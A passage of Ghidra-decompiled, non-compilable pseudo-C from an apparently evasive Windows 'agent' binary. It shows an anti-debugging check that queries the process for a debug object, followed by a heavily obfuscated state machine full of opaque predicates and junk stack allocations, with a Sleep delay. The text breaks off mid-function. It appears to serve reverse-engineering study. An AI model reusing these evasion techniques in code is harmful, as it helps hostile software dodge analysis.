/*
 * agent/unknown/block_140011170.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 6   range: 0x1400110d0 - 0x140016a20
 */

/* ---- FUN_1400110d0 @ 0x1400110d0 ---- */
bool FUN_1400110d0(void)

{
  code *pcVar1;
  int iVar2;
  HANDLE pvVar3;
  bool local_19;
  longlong local_18 [2];
  
  if (DAT_1400ab220 == (code *)0x0) {
    dynapi_ntdll();
  }
  pcVar1 = DAT_1400ab220;
  if (DAT_1400ab220 == (code *)0x0) {
    local_19 = false;
  }
  else {
    local_18[0] = 0;
    pvVar3 = GetCurrentProcess();
    iVar2 = (*pcVar1)(pvVar3,0x1e,local_18,8,0);
    local_19 = false;
    if ((-1 < iVar2) && (local_19 = false, local_18[0] != 0)) {
      local_19 = local_18[0] != -1;
    }
  }
  return local_19;
}

/* ---- unknown_large_2 @ 0x140011170 ---- */
void unknown_large_2(void)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined *puVar10;
  char cVar11;
  uint uVar12;
  uint *puVar13;
  longlong lVar14;
  longlong lVar15;
  longlong lVar16;
  longlong lVar17;
  byte bVar18;
  byte bVar19;
  ulonglong uVar20;
  ulonglong uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  double *pdVar27;
  undefined1 *puVar28;
  undefined1 *puVar29;
  int iVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  ulonglong uVar35;
  undefined8 uVar36;
  int iVar37;
  ulonglong uVar38;
  ulonglong uVar39;
  uint uVar40;
  int iVar41;
  bool bVar42;
  undefined1 auStack_258 [24];
  undefined8 local_240;
  uint local_238 [2];
  code *local_230;
  undefined8 local_228;
  undefined8 local_220;
  undefined8 local_218;
  undefined8 local_210;
  undefined8 local_208;
  undefined8 local_200;
  undefined8 local_1f8;
  undefined8 local_1f0;
  undefined8 local_1e8;
  undefined8 local_1e0;
  undefined8 local_1d8;
  undefined8 local_1d0;
  undefined8 local_1c8;
  undefined8 local_1c0;
  undefined8 local_1b8;
  undefined8 local_1b0;
  undefined8 local_1a8;
  undefined8 local_1a0;
  undefined8 local_198;
  undefined8 local_190;
  undefined8 local_188;
  undefined8 local_180;
  uint local_174;
  uint local_170;
  uint local_16c;
  uint local_168;
  uint local_164 [3];
  undefined4 local_158;
  uint local_154;
  uint local_150;
  uint local_14c;
  uint local_148;
  uint local_144;
  uint local_140;
  uint local_13c;
  uint local_138;
  uint local_134;
  uint local_130;
  uint local_12c;
  uint local_128;
  uint local_124;
  uint local_120;
  uint local_11c;
  uint local_118;
  uint local_114;
  uint local_110 [3];
  undefined1 local_104;
  undefined1 local_e4;
  undefined1 local_e0;
  undefined1 local_dc;
  undefined1 local_d4;
  undefined1 local_cc;
  undefined1 local_c4;
  undefined1 local_bc;
  undefined1 local_a8;
  undefined1 local_9c;
  undefined1 local_8c;
  undefined1 local_84;
  undefined1 local_80;
  undefined1 local_78;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint *local_68;
  uint *local_60;
  uint local_58;
  undefined4 local_54;
  uint local_50;
  undefined1 local_49;
  uint local_48;
  uint local_44;
  
  puVar28 = auStack_258;
  local_44 = (uint)&local_49 ^ 0x3c149a6e;
  local_54 = 0xd18a514b;
  local_164[1] = 0x2ee1e332;
  local_188 = 0x981cd40d89897d2a;
  local_180 = DAT_1400a8818;
  local_240 = 0xa9adcf095b275785;
  local_158 = 0x20329229;
  local_114 = (uint)&local_114 ^ 0xb768ac68;
  local_174 = 0x9f58028f;
  local_68 = local_238;
  local_60 = &local_174;
  uVar34 = (uint)&local_49;
  local_48 = uVar34 ^ 0x37031935;
  local_134 = 0;
  local_154 = 0;
  local_130 = 0;
  local_150 = 0;
  local_12c = 0;
  local_14c = 0;
  local_128 = 0;
  local_148 = 0;
  local_124 = 0;
  local_144 = 0;
  local_50 = (uint)&local_49 ^ 0xd239e8ae;
  local_120 = (uint)&local_120 ^ 0x75433968;
  local_170 = (uint)&local_170 ^ 0x1e478401;
  local_110[0] = (uint)local_110 ^ 0x2b68f73e;
  local_16c = (uint)&local_16c ^ 0x290eaa51;
  local_168 = (uint)&local_168 ^ 0x511382a9;
  local_164[0] = (uint)local_164 ^ 0xc374879;
  local_238[1] = 0x6de96dd3;
  uVar40 = (uVar34 ^ 0xba16078f) + 0xb65f1bfa;
  uVar31 = (uVar34 ^ 0xba16078f) + 0xb65f1bfa;
  local_78 = uVar40 + (uVar34 ^ 0xba16078f ^ uVar40) * -0x49a0e405 ==
             uVar31 + (uVar34 ^ 0xba16078f ^ uVar31) * -0x49a0e405 + 1;
  puVar13 = local_68;
  if ((bool)local_78) {
    puVar13 = local_60;
  }
  *puVar13 = uVar34 ^ 0x25993fda ^ uVar34 ^ 0x5ad9e744;
  uVar22 = 0;
  local_140 = 0;
  local_11c = 0;
  local_13c = 0;
  local_118 = 0;
  local_138 = 0;
  uVar23 = 0;
  uVar40 = 0;
  uVar31 = 0;
  uVar34 = 0;
  while( true ) {
    while( true ) {
      while( true ) {
        while( true ) {
          while( true ) {
            uVar26 = (uint)&local_49;
            uVar12 = local_44 ^ uVar26 ^ 0x52681215;
            uVar25 = local_44 ^ uVar26 ^ 0x52681215;
            bVar42 = (uVar12 * -0xadcc580 ^ uVar12 * -0x6815b98b >> 0xd) ==
                     (uVar25 * -0xadcc580 ^ uVar25 * -0x6815b98b >> 0xd);
            uVar12 = local_44 ^ 0xe0cc0d6a;
            uVar25 = local_44 ^ 0xe0cc0d6a;
            if ((((local_44 ^ uVar26) + 0x2f99e742 ^ 0x300) * 0x1c221800 >> 0xc & 1) == 0) {
              bVar42 = bVar42 && uVar12 + 0x5d5e006a + (uVar12 ^ uVar12 + 0x5d5e006a) * 0x5d5e006b
                                 == uVar25 + 0x5d5e006a +
                                    (uVar25 ^ uVar25 + 0x5d5e006a) * 0x5d5e006b;
            }
            uVar12 = local_44 ^ 0x85c24c7a;
            uVar26 = local_44 ^ 0x85c24c7a;
            if (!(bool)((bVar42 | uVar12 + 0x11afa86d + (uVar12 ^ uVar12 + 0x11afa86d) * 0x11afa86d
                                  == uVar26 + 0x11afa86e +
                                     (uVar26 ^ uVar26 + 0x11afa86d) * 0x11afa86d) &
                       (bVar42 | ((local_44 ^ 0x565985f0) * 0x37a41e80 ^
                                 (local_44 ^ 0x565985f0) * 0x246f483d >> 0xd) ==
                                 ((local_44 ^ 0x565985f0) * 0x37a41e80 ^
                                 (local_44 ^ 0x565985f0) * 0x246f483d >> 0xd)))) {
              *(undefined8 *)(puVar28 + -8) = 0x1400164f7;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140016507;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140016517;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0xf697b000;
              uVar12 = (*puVar13 ^ 0x2c0aa9cf) * -0x61c8864f;
              uVar12 = uVar12 ^ uVar12 >> 7;
              *pdVar27 = (double)(int)uVar12;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x18;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x2c;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 8;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x26;
              uVar36 = CONCAT44(uVar12,uVar12);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140016571;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            uVar12 = local_48 + 0x929264f4 ^ 0x32e257d0;
            uVar26 = local_48 + 0x929264f4 ^ 0x32e257d0;
            puVar13 = local_68;
            if ((uVar12 * -0x7e66d800 | uVar12 * -0x5f8fccdb >> 0x15) ==
                (uVar26 * -0x7e66d800 | uVar26 * -0x5f8fccdb >> 0x15) + 1) {
              puVar13 = local_60;
            }
            uVar12 = ((*puVar13 ^ 0xa11a92a2) * -0x350250df + 0xa9b7815c) % 3;
            if (uVar12 != 0) break;
            uVar33 = (uint)&local_49;
            uVar12 = (local_44 ^ uVar33) + 0xb017a521 ^ 0x3d8ed453;
            uVar26 = DAT_1400c3820 + (uVar12 * -0x34746800 | uVar12 * -0x72668e8d >> 0x15);
            bVar19 = (byte)DAT_1400c3820 ^ (byte)&local_49;
            bVar18 = bVar19 & 0x1f;
            bVar19 = bVar19 & 0x1f;
            bVar42 = (ulonglong)
                     (((uVar33 << bVar18 | uVar33 >> 0x20 - bVar18) ^
                      (uint)((ulonglong)&local_49 >> 0xd) & 0x7ffff) * -0x52794f77) % 0xffd ==
                     (ulonglong)
                     (((uVar33 << bVar19 | uVar33 >> 0x20 - bVar19) ^ uVar33 >> 0xd) * -0x17ac4461)
                     % 0xffd;
            uVar12 = local_44 + 0xfd5b7baf ^ 0xde5c9f21;
            uVar25 = local_44 + 0xfd5b7baf ^ 0xde5c9f21;
            if ((((local_44 ^ uVar33) + 0x61e94a55 ^ 0xcdac4) * 0x2c848800 >> 0x1e & 1) == 0) {
              bVar42 = bVar42 && (uVar12 * 0x3f247800 | uVar12 * 0x2307e48f >> 0x15) ==
                                 (uVar25 * 0x3f247800 | uVar25 * 0x2307e48f >> 0x15);
            }
            uVar12 = local_44 + 0x23340a30 ^ 0xc90e32d9;
            uVar25 = local_44 + 0x23340a30 ^ 0xc90e32d9;
            DAT_1400c3820 = uVar26;
            if (!(bool)((bVar42 | (uVar12 * -0x2e38b800 | uVar12 * -0x15c5c717 >> 0x15) ==
                                  (uVar25 * -0x2e38b800 | uVar25 * -0x15c5c717 >> 0x15) + 1) &
                       (bVar42 | ((local_44 ^ 0x3ea914f0) * 0x52f97780 ^
                                 (local_44 ^ 0x3ea914f0) * 0x36a5f2ef >> 0xd) ==
                                 ((local_44 ^ 0x3ea914f0) * 0x52f97780 ^
                                 (local_44 ^ 0x3ea914f0) * 0x36a5f2ef >> 0xd)))) {
              *(undefined8 *)(puVar28 + -8) = 0x140015c7d;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140015c8d;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140015c9d;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0x2bef0c0b;
              uVar12 = (*puVar13 ^ 0x60f065e7) * -0x61c8864f;
              uVar12 = uVar12 ^ uVar12 >> 7;
              *pdVar27 = (double)(int)uVar12;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x38;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x75;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x4b;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x79;
              uVar36 = CONCAT44(uVar12,uVar12);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140015cf7;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            uVar12 = local_48 + 0xe80de521 ^ 0x5622f2ff;
            uVar26 = local_48 + 0xe80de521 ^ 0x5622f2ff;
            puVar13 = local_68;
            if ((uVar12 * 0x78bef800 | uVar12 * -0x41d0e821 >> 0x15) ==
                (uVar26 * 0x78bef800 | uVar26 * -0x41d0e821 >> 0x15) + 1) {
              puVar13 = local_60;
            }
            uVar12 = (*puVar13 ^ 0x5a81df6b) * 0x16c6f041 + 0x21658b28;
            uVar12 = (uVar12 * 0x10000 | uVar12 >> 0x10) ^ 0x313d6fab;
            if (uVar12 == 0x8db5f200) {
              uVar12 = 0xe6dec9fb;
              if (((local_50 ^ (uint)&local_49 ^ 0x77ed) * -0x6887b857 >> 0xf & 1) == 0) {
                uVar12 = 0x5d969f7c;
              }
              uVar26 = local_48 + 0x8686d417 ^ 0x7c07228e;
              uVar25 = local_48 + 0x8686d417 ^ 0x7c07228e;
              puVar13 = local_68;
              if ((uVar26 * 0xfb4c800 | uVar26 * -0x57e0967 >> 0x15) ==
                  (uVar25 * 0xfb4c800 | uVar25 * -0x57e0967 >> 0x15) + 1) {
                puVar13 = local_60;
              }
              *puVar13 = uVar12;
              local_1c0 = 0x14001635b;
            }
            else if (uVar12 == 0x9b3da899) {
              uVar12 = local_44 + 0xe53f7951 ^ 0x6a0f613c;
              uVar25 = local_44 + 0xe53f7951 ^ 0x6a0f613c;
              uVar33 = (local_44 ^ (uint)&local_49 ^ 0xf19b6bad) * -0x42422b5;
              uVar26 = local_44 + 0x64111827 ^ 0xa81a7c72;
              uVar24 = local_44 + 0x64111827 ^ 0xa81a7c72;
              if ((((uVar33 >> 0x18 ^ uVar33 >> 4) & 1) == 0 &&
                  (uVar12 * -0x7f3c9800 | uVar12 * -0x70cfe793 >> 0x15) !=
                  (uVar25 * -0x7f3c9800 | uVar25 * -0x70cfe793 >> 0x15)) &&
                  ((uVar26 * 0x5b22a800 | uVar26 * -0x33f49bab >> 0x15) !=
                   (uVar24 * 0x5b22a800 | uVar24 * -0x33f49bab >> 0x15) + 1 ||
                  ((local_44 ^ 0xb1962ed) * -0x50bc1980 ^ (local_44 ^ 0xb1962ed) * 0x6b5e87cd >> 0xd
                  ) != ((local_44 ^ 0xb1962ed) * -0x50bc1980 ^
                       (local_44 ^ 0xb1962ed) * 0x6b5e87cd >> 0xd))) {
                *(undefined8 *)(puVar28 + -8) = 0x140015943;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140015953;
                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140015963;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0x74134415;
                uVar12 = (*puVar13 ^ 0x2feab221) * -0x61c8864f;
                uVar12 = uVar12 ^ uVar12 >> 7;
                *pdVar27 = (double)(int)uVar12;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0x2d;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x7c;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x3e;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x42;
                uVar36 = CONCAT44(uVar12,uVar12);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x1400159bd;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              local_120 = (int)&local_120 + 0x8a4823fb;
              local_230 = Sleep_exref;
              *(undefined8 *)(puVar28 + -0x28) = 0x1400159f2;
              Sleep(2000);
              puVar13 = local_68;
              if (((local_48 ^ 0x5e7a7702) * -0x74821e80 ^
                  (local_48 ^ 0x5e7a7702) * 0x3d16fbc3 >> 0xd) ==
                  ((local_48 ^ 0x5e7a7702) * -0x74821e80 ^
                  (local_48 ^ 0x5e7a7702) * 0x3d16fbc3 >> 0xd) + 1) {
                puVar13 = local_60;
              }
              *puVar13 = 0x7f40d89e;
              local_1d8 = 0x14001635b;
            }
            else if (uVar12 == 0xc81a3a9) {
              uVar31 = (uint)&local_49;
              iVar41 = uVar31 + local_44;
              iVar37 = uVar31 * uVar31;
              iVar30 = local_44 * local_44;
              bVar42 = iVar41 * iVar41 * iVar41 * iVar41 * iVar41 ==
                       iVar37 * iVar37 * uVar31 + iVar37 * iVar37 * local_44 * 5 +
                       iVar30 * iVar30 * local_44 + iVar37 * uVar31 * iVar30 * 10 +
                       iVar37 * iVar30 * local_44 * 10 + uVar31 * iVar30 * iVar30 * 5;
              if ((((local_44 ^ uVar31) + 0x3f190fd7 ^ 0xdbd513) * -0x383d253b >> 0x17 & 1) == 0) {
                bVar42 = bVar42 && ((local_44 ^ 0x87e8f36) * -0x2644080 ^
                                   (local_44 ^ 0x87e8f36) * -0x2204c881 >> 0xd) ==
                                   ((local_44 ^ 0x87e8f36) * -0x2644080 ^
                                   (local_44 ^ 0x87e8f36) * -0x2204c881 >> 0xd);
              }
              uVar31 = local_44 + 0x39de4b4f ^ 0xe1b7e961;
              uVar22 = local_44 + 0x39de4b4f ^ 0xe1b7e961;
              uVar12 = local_44 + 0x22601e93 ^ 0xcab784c6;
              uVar26 = local_44 + 0x22601e93 ^ 0xcab784c6;
              local_74 = uVar23;
              local_58 = uVar40;
              if (!(bool)((bVar42 | (uVar31 * 0x4d117800 | uVar31 * -0x27965dd1 >> 0x15) ==
                                    (uVar22 * 0x4d117800 | uVar22 * -0x27965dd1 >> 0x15) + 1) &
                         (bVar42 | (uVar12 * -0x432d5800 | uVar12 * -0x172865ab >> 0x15) ==
                                   (uVar26 * -0x432d5800 | uVar26 * -0x172865ab >> 0x15)))) {
                *(undefined8 *)(puVar28 + -8) = 0x140011902;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140011912;
                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140011922;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0x133ee48e;
                uVar31 = (*puVar13 ^ 0x3965e00) * -0x61c8864f;
                uVar31 = uVar31 ^ uVar31 >> 7;
                *pdVar27 = (double)(int)uVar31;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0x2c;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 4;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x67;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x61;
                uVar36 = CONCAT44(uVar31,uVar31);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x14001197c;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              uVar22 = ((uint)&local_49 & 3) + 1;
              local_84 = ((local_48 ^ 0x1fc2a058) * 0x7e79b680 ^
                         (local_48 ^ 0x1fc2a058) * -0x53030c93 >> 0xd) ==
                         ((local_48 ^ 0x1fc2a058) * 0x7e79b680 ^
                         (local_48 ^ 0x1fc2a058) * -0x53030c93 >> 0xd) + 1;
              puVar13 = local_68;
              if ((bool)local_84) {
                puVar13 = local_60;
              }
              *puVar13 = 0x16c751a2;
              local_1f8 = 0x14001635b;
              uVar31 = 0;
              uVar23 = local_74;
              uVar40 = local_58;
              local_144 = uVar22;
            }
            else if (uVar12 == 0xd0c3509) {
              uVar12 = (uint)&local_49;
              bVar42 = uVar12 * uVar12 + local_44 * local_44 + uVar12 * local_44 * 2 ==
                       (uVar12 + local_44) * (uVar12 + local_44);
              uVar12 = local_44 ^ uVar12 ^ 0xa0c13f42;
              if ((uVar12 + 0x9914ca5a + (uVar12 ^ uVar12 + 0x9914ca5a) * -0x66eb35a5 >> 4 & 1) == 0
                 ) {
                bVar42 = bVar42 && ((local_44 ^ 0x4115401e) * -0x661ae080 ^
                                   (local_44 ^ 0x4115401e) * -0x22cc35c1 >> 0xd) ==
                                   ((local_44 ^ 0x4115401e) * -0x661ae080 ^
                                   (local_44 ^ 0x4115401e) * -0x22cc35c1 >> 0xd);
              }
              uVar12 = local_44 ^ 0x42da7554;
              uVar26 = local_44 ^ 0x42da7554;
              if (!(bool)((bVar42 | uVar12 + 0xb30aa936 +
                                    (uVar12 ^ uVar12 + 0xb30aa936) * -0x4cf556c9 ==
                                    uVar26 + 0xb30aa937 +
                                    (uVar26 ^ uVar26 + 0xb30aa936) * -0x4cf556c9) &
                         (bVar42 | ((local_44 ^ 0x889dc425) * 0x18925880 ^
                                   (local_44 ^ 0x889dc425) * 0x623124b1 >> 0xd) ==
                                   ((local_44 ^ 0x889dc425) * 0x18925880 ^
                                   (local_44 ^ 0x889dc425) * 0x623124b1 >> 0xd)))) {
                *(undefined8 *)(puVar28 + -8) = 0x140011bed;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140011bfd;
                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140011c0d;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0x593bc2d;
                uVar12 = (*puVar13 ^ 0x925a238c) * -0x61c8864f;
                uVar12 = uVar12 ^ uVar12 >> 7;
                *pdVar27 = (double)(int)uVar12;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x1e;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 6;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 99;
                uVar36 = CONCAT44(uVar12,uVar12);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140011c67;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              uVar31 = uVar31 + 1;
              uVar12 = 0xb1edfec8;
              if (uVar31 < uVar22) {
                uVar12 = 0x16c751a2;
              }
              uVar26 = local_48 ^ 0xbcecc544;
              uVar25 = local_48 ^ 0xbcecc544;
              local_8c = uVar26 + 0x34799e2d + (uVar26 ^ uVar26 + 0x34799e2d) * 0x34799e2d ==
                         uVar25 + 0x34799e2e + (uVar25 ^ uVar25 + 0x34799e2d) * 0x34799e2d;
              puVar13 = local_68;
              if ((bool)local_8c) {
                puVar13 = local_60;
              }
              *puVar13 = uVar12;
              local_1a8 = 0x14001635b;
              local_124 = uVar31;
            }
            else if (uVar12 == 0x1fa3d67e) {
              uVar33 = (uint)&local_49;
              uVar39 = (ulonglong)&local_49 & 0xffffffff;
              uVar12 = local_44 ^ uVar33 ^ 0x8eef3b67;
              uVar26 = DAT_1400c3820 + (uVar12 * 0x1d49aa80 ^ uVar12 * 0x4e3a9355 >> 0xd);
              uVar38 = (ulonglong)local_44 * 0x25;
              uVar21 = (ulonglong)DAT_1400c3820 * 0x3d;
              uVar20 = uVar38 + uVar39 * 4 + uVar21;
              uVar35 = uVar38 % 0xfb + uVar39 * 4 + ((uVar39 << 2) / 0xfb) * -0xfb + uVar21 % 0xfb;
              auVar7._8_8_ = 0;
              auVar7._0_8_ = uVar35;
              uVar38 = uVar38 % 0x1fd + uVar39 * 4 + ((uVar39 << 2) / 0x1fd) * -0x1fd +
                       uVar21 % 0x1fd;
              auVar8._8_8_ = 0;
              auVar8._0_8_ = uVar38;
              bVar42 = uVar20 % 0xfb ==
                       uVar35 + SUB168(auVar7 * ZEXT816(0x105197f7d734042),8) * -0xfb &&
                       (((int)uVar20 + (int)(uVar20 / 0x1fd) * -0x1fd ^
                        (int)uVar38 + SUB164(auVar8 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) &
                       0xffffU) == 0;
              uVar12 = local_44 ^ 0x6ce7cf08;
              uVar25 = local_44 ^ 0x6ce7cf08;
              uVar33 = (local_44 ^ uVar33 ^ 0x2cc85fcd) * -0x7742d125;
              if (((uVar33 >> 0x19 ^ uVar33 >> 5) & 1) == 0) {
                bVar42 = bVar42 && uVar12 + 0xe7d02efc +
                                   (uVar12 ^ uVar12 + 0xe7d02efc) * -0x182fd103 ==
                                   uVar25 + 0xe7d02efc +
                                   (uVar25 ^ uVar25 + 0xe7d02efc) * -0x182fd103;
              }
              uVar12 = local_44 ^ 0x6199001f;
              uVar25 = local_44 ^ 0x6199001f;
              uVar33 = local_44 + 0x2c53bd2a ^ 0x2f506e08;
              uVar24 = local_44 + 0x2c53bd2a ^ 0x2f506e08;
              DAT_1400c3820 = uVar26;
              local_74 = uVar23;
              local_70 = uVar34;
              local_6c = uVar31;
              local_58 = uVar40;
              if (!(bool)((bVar42 | uVar12 + 0x57b1b5c9 +
                                    (uVar12 ^ uVar12 + 0x57b1b5c9) * 0x57b1b5c9 ==
                                    uVar25 + 0x57b1b5ca +
                                    (uVar25 ^ uVar25 + 0x57b1b5c9) * 0x57b1b5c9) &
                         (bVar42 | (uVar33 * 0x1e991800 | uVar33 * 0x303d323 >> 0x15) ==
                                   (uVar24 * 0x1e991800 | uVar24 * 0x303d323 >> 0x15)))) {
                *(undefined8 *)(puVar28 + -8) = 0x14001568f;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x14001569f;
                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x1400156af;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0x9423c982;
                uVar34 = (*puVar13 ^ 0x44751f40) * -0x61c8864f;
                uVar34 = uVar34 ^ uVar34 >> 7;
                *pdVar27 = (double)(int)uVar34;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0x57;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x35;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 1;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x6b;
                uVar36 = CONCAT44(uVar34,uVar34);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140015709;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              puVar13 = local_68;
              if (((local_48 ^ 0x894b20c0) * 0x50bd0980 ^ (local_48 ^ 0x894b20c0) * 0x6a17a13 >> 0xd
                  ) == ((local_48 ^ 0x894b20c0) * 0x50bd0980 ^
                       (local_48 ^ 0x894b20c0) * 0x6a17a13 >> 0xd) + 1) {
                puVar13 = local_60;
              }
              *puVar13 = 0xdcd9b7b3;
              local_1d0 = 0x14001635b;
              uVar23 = local_74;
              uVar40 = local_58;
              uVar31 = local_6c;
              uVar34 = local_70;
            }
            else if (uVar12 == 0x71608bf7) {
              iVar30 = (uint)&local_49 * 0x9e37;
              uVar26 = iVar30 + 0x7040;
              uVar12 = iVar30 + 0x8545;
              bVar42 = ((uVar26 ^ (uVar26 & 0xffff) >> 7) * 0xf301 + 0x8906 & 0xffff) ==
                       ((uVar12 ^ (uVar12 & 0xffff) >> 7) * 0xf301 + 0xd2f6 & 0xffff);
              uVar26 = local_44 + 0xaf38cc22 ^ 0x2cbcc7ff;
              uVar25 = local_44 + 0xaf38cc22 ^ 0x2cbcc7ff;
              uVar12 = (local_44 ^ (uint)&local_49 ^ 0x168a6ebb) * 0xe8e6af9;
              if (((uVar12 >> 0x1c ^ uVar12 >> 8) & 1) == 0) {
                bVar42 = bVar42 && (uVar26 * 0x205ee800 | uVar26 * -0x7c7bf423 >> 0x15) ==
                                   (uVar25 * 0x205ee800 | uVar25 * -0x7c7bf423 >> 0x15);
              }
              uVar12 = local_44 ^ 0x7073ca73;
              uVar26 = local_44 ^ 0x7073ca73;
              local_74 = uVar23;
              local_58 = uVar40;
              if (!(bool)((bVar42 | uVar12 + 0xb27f94d2 +
                                    (uVar12 ^ uVar12 + 0xb27f94d2) * -0x4d806b2d ==
                                    uVar26 + 0xb27f94d3 +
                                    (uVar26 ^ uVar26 + 0xb27f94d2) * -0x4d806b2d) &
                         (bVar42 | ((local_44 ^ 0xf6052a44) * 0x13d06b80 ^
                                   (local_44 ^ 0xf6052a44) * 0x2627a0d7 >> 0xd) ==
                                   ((local_44 ^ 0xf6052a44) * 0x13d06b80 ^
                                   (local_44 ^ 0xf6052a44) * 0x2627a0d7 >> 0xd)))) {
                *(undefined8 *)(puVar28 + -8) = 0x140011597;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x1400115a7;
